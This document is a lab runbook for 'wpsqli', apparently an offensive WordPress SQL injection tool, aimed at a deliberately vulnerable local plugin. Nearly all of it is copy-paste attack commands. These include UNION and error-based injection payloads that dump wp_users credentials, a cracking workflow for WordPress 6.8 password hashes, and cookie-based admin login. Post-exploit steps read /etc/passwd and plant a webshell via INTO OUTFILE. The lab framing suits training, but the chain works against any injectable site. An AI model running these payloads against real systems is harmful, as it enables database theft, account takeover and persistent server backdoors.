# wpsqli Lab Runbook

Every command, in execution order, copy-pasteable. Each section is self-contained; bash variables shared across sections are set at the top of section 0.

- **Target:** `http://127.0.0.1:8080` (lab WordPress on PHP built-in server)
- **Tool:** `wpsqli` (with `pwn` + `gui` workflow commands)
- **Lab plugin:** `labvuln` (deliberately vulnerable — see `lab/README.md`)

---

## 0. Environment / shared variables

Run these once at the start of any session.

```bash
# Paths (adjust to your install)
export WP_DIR=/path/to/wordpress
export LOOT=$HOME/wpsqli-loot
export WPSQLI_SRC=/path/to/wpsqli   # repo root

# Target endpoint (the labvuln AJAX sink)
export TARGET="http://127.0.0.1:8080/wp-admin/admin-ajax.php?action=labvuln_lookup&id=1"

# DB creds (from wp-config.php)
export DB_HOST=127.0.0.1
export DB_PORT=3306                 # 3307 on some setups
export DB_USER=wpuser
export DB_PASS='wppass_change_me'
export DB_NAME=wordpress

# Convenience: URL-encode helper
urlenc() { python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$1"; }
```

---

## 1. Orient — confirm WP server + DB + plugin state

```bash
# Is the WP server up?
ss -tlnp 2>/dev/null | grep ':8080'

# Which php process is serving it (and from where)?
pgrep -af 'php -S' | head -1

# Is the DB reachable with wp-config creds?
mysql -h$DB_HOST -P$DB_PORT -u$DB_USER -p"$DB_PASS" $DB_NAME -e "SELECT VERSION();"

# Is labvuln active?
mysql -h$DB_HOST -P$DB_PORT -u$DB_USER -p"$DB_PASS" $DB_NAME \
  -e "SELECT option_value FROM wp_options WHERE option_name='active_plugins';"
```

---

## 2. Lab setup (only needed if labvuln isn't deployed yet)

```bash
# Drop the deliberately-vulnerable plugin in place
mkdir -p $WP_DIR/wp-content/plugins/labvuln
cp $WPSQLI_SRC/lab/labvuln/labvuln.php $WP_DIR/wp-content/plugins/labvuln/

# Activate it via direct DB write (no wp-cli on the box)
PLUGIN_REL='labvuln/labvuln.php'
LEN=${#PLUGIN_REL}
SERIALIZED="a:1:{i:0;s:${LEN}:\"${PLUGIN_REL}\";}"

mysql -h$DB_HOST -P$DB_PORT -u$DB_USER -p"$DB_PASS" $DB_NAME -e "
  UPDATE wp_options SET option_value='${SERIALIZED}' WHERE option_name='active_plugins';
  SELECT option_value FROM wp_options WHERE option_name='active_plugins';"
```

---

## 3. Manual ground-truth probes (curl, before any tooling)

```bash
# Baseline — legitimate id=1
curl -s "$TARGET" | head -c 400

# UNION-based dump of wp_users (integer context, no leading quote)
PAYLOAD="0 UNION SELECT user_login, user_pass, user_email FROM wp_users-- -"
curl -s "${TARGET%id=1}id=$(urlenc "$PAYLOAD")"

# ERROR-based version leak via extractvalue
PAYLOAD="1 AND extractvalue(1,concat(0x7e,version()))-- -"
curl -s "${TARGET%id=1}id=$(urlenc "$PAYLOAD")"

# BOOLEAN delta (response size differs based on truthiness)
curl -s "${TARGET%id=1}id=1%20AND%201=1" | wc -c   # → ~167 bytes (true)
curl -s "${TARGET%id=1}id=1%20AND%201=2" | wc -c   # → ~105 bytes (false)
```

---

## 4. wpsqli — `scan` → `enum` → `detect` → `exploit` (the long way)

```bash
# Recon
wpsqli scan -u http://127.0.0.1:8080 --out $LOOT/scan.json
wpsqli enum -u http://127.0.0.1:8080 --out $LOOT/enum.json

# Detect injection points on the labvuln endpoint
wpsqli detect \
  -u "$TARGET" --param id \
  --out $LOOT/detect.json

# Confirm injection + extract creds via UNION
wpsqli exploit \
  -u "$TARGET" --param id --technique union \
  --dump wp_users --columns "user_login,user_pass,user_email" \
  --out $LOOT/exploit_wp_users.json
```

---

## 5. wpsqli `pwn` — same chain in one command

```bash
# All four phases (scan, enum, detect, exploit) + writes playbook + REPORT.md
wpsqli pwn \
  -u "$TARGET" --param id \
  --dump wp_users --columns "user_login,user_pass,user_email" \
  --out-dir $LOOT/pwn-run

# Faster, when you've already done recon and just want detect+exploit:
wpsqli pwn -u "$TARGET" --param id --skip-recon --out-dir $LOOT/pwn-run
```

---

## 5b. wpsqli `gui` — same chain in a browser

```bash
# First-run only: inject Flask into the wpsqli pipx venv
pipx inject wpsqli flask

# Boot the dashboard (binds 127.0.0.1 only — no auth, do not expose externally)
wpsqli gui --host 127.0.0.1 --port 5050
```

Then open <http://127.0.0.1:5050/> in a browser:

- paste target URL into the form
- click **▶ run pwn** → server kicks `wpsqli pwn` as a subprocess
- run page polls `/run/<id>/status` every 1.5 s and shows phases live
- all artifacts (JSON + REPORT.md + run.log) are downloadable from the run page

Per-run artifacts default to `$HOME/Desktop/wpsqli-loot/gui-runs/<run_id>/`. Override with `--runs-root /path/to/dir`.

---

## 6. Crack the WP 6.8+ hash (custom shape, no native hashcat mode)

WP 6.8 stores `$wp` + `bcrypt( base64( HMAC-SHA384( password, "wp-sha384" ) ) )`. Hashcat doesn't ship a mode for this shape. Use the bundled Python cracker.

```bash
# Single-process (slow, easy to debug)
python3 $WPSQLI_SRC/tools/crack_wp68.py "$ADMIN_HASH" wordlist.txt

# Parallel (4 workers, ~6-8 candidates/s on a 4-core box at bcrypt cost 12)
python3 $WPSQLI_SRC/tools/crack_wp68_parallel.py "$ADMIN_HASH" wordlist.txt 4

# Use the bundled quick-pass list
python3 $WPSQLI_SRC/tools/crack_wp68_parallel.py "$ADMIN_HASH" \
  $WPSQLI_SRC/tools/wordlists/wp_admin_quick.txt 4
```

---

## 7. Auth chain — log into wp-admin once you have the cleartext

Replace `<PWD>` with the cracked password.

```bash
# Manual login via curl (saves cookie jar)
curl -c $LOOT/wp.cookies -s -o /dev/null \
  -d "log=$ADMIN_USER&pwd=<PWD>&wp-submit=Log+In&redirect_to=&testcookie=1" \
  -b "wordpress_test_cookie=WP+Cookie+check" \
  http://127.0.0.1:8080/wp-login.php

# Confirm session
curl -s -b $LOOT/wp.cookies "http://127.0.0.1:8080/wp-admin/" \
  | grep -o '<title>[^<]*</title>'

# Or via wpsqli auth-login (does the same dance, persists the cookie)
wpsqli auth-login \
  -u http://127.0.0.1:8080 \
  --username "$ADMIN_USER" --password "<PWD>" \
  --save-cookie $LOOT/wp.cookies
```

---

## 8. Authenticated fuzzing — broader surface than unauth detect

```bash
COOKIE=$(cat $LOOT/wp.cookies)

wpsqli --cookie "$COOKIE" detect \
  -u "$TARGET" --param id --all \
  --out $LOOT/detect_authed.json
```

---

## 9. Post-exploit (only if the DB user has FILE privilege)

Check first:

```bash
mysql -h$DB_HOST -P$DB_PORT -u$DB_USER -p"$DB_PASS" mysql \
  -e "SELECT user, file_priv FROM mysql.user WHERE user = current_user();"
```

If `file_priv=Y`:

```bash
# Read server-side files via LOAD_FILE()
wpsqli file-read \
  -u "$TARGET" --param id --technique union \
  --path /etc/passwd

# Drop a webshell via INTO OUTFILE (lab only — leaves a real backdoor)
wpsqli shell \
  -u "$TARGET" --param id \
  --columns 3 --reflect 0 \
  --target-path /var/www/html/wp-content/uploads/s.php \
  --shell-kind minimal
```

---

## 10. Cleanup

When you're done with the demo:

```bash
# Deactivate labvuln
mysql -h$DB_HOST -P$DB_PORT -u$DB_USER -p"$DB_PASS" $DB_NAME -e "
  UPDATE wp_options SET option_value='a:0:{}' WHERE option_name='active_plugins';"

# Remove the plugin directory
rm -rf $WP_DIR/wp-content/plugins/labvuln

# Stop the WP server
kill $(cat /path/to/wordpress-site/server.pid) 2>/dev/null || true
```

---

## Patch notes

Bug fixes and additions landed during this project:

### `engines/exploiter.py`

- Multi-context UNION probe (`0 `, `1' `, `1) `, `1)) `, `1" `).
- Tightened error heuristic to explicit MySQL/MariaDB signatures, not the substring `"error"` (broke against `last_error` JSON keys).
- Split `union_with()` → `union_scalar()` + `union_dump()`, so `FROM`/`LIMIT` attaches to the outer SELECT, not inside the reflected column.
- `target=` label uses `[param=…]` form, not the misleading `url+?+param`.

### `engines/detector.py`

- Generic vector now preserves the URL's query string verbatim (no more `urljoin` path-rewriting that was dropping `?action=…`).

### `reports/writer.py`

- `auto()` honors the user's `--out` path for unknown extensions instead of silently renaming to `path + ".json"`.

### `cli.py` and `gui/`

- New `wpsqli pwn` command: targeted scan→enum→detect→exploit with per-phase `playbook.json` + auto `REPORT.md`.
- New `wpsqli gui` command: boots a Flask dashboard wrapping `pwn`.
- New `gui/` sub-package: Flask routes (`app.py`), templates (`dashboard/run/report.html`), dark theme (`static/style.css`).

---

*wpsqli — built by **Christ Jalabi**. MIT-licensed.*
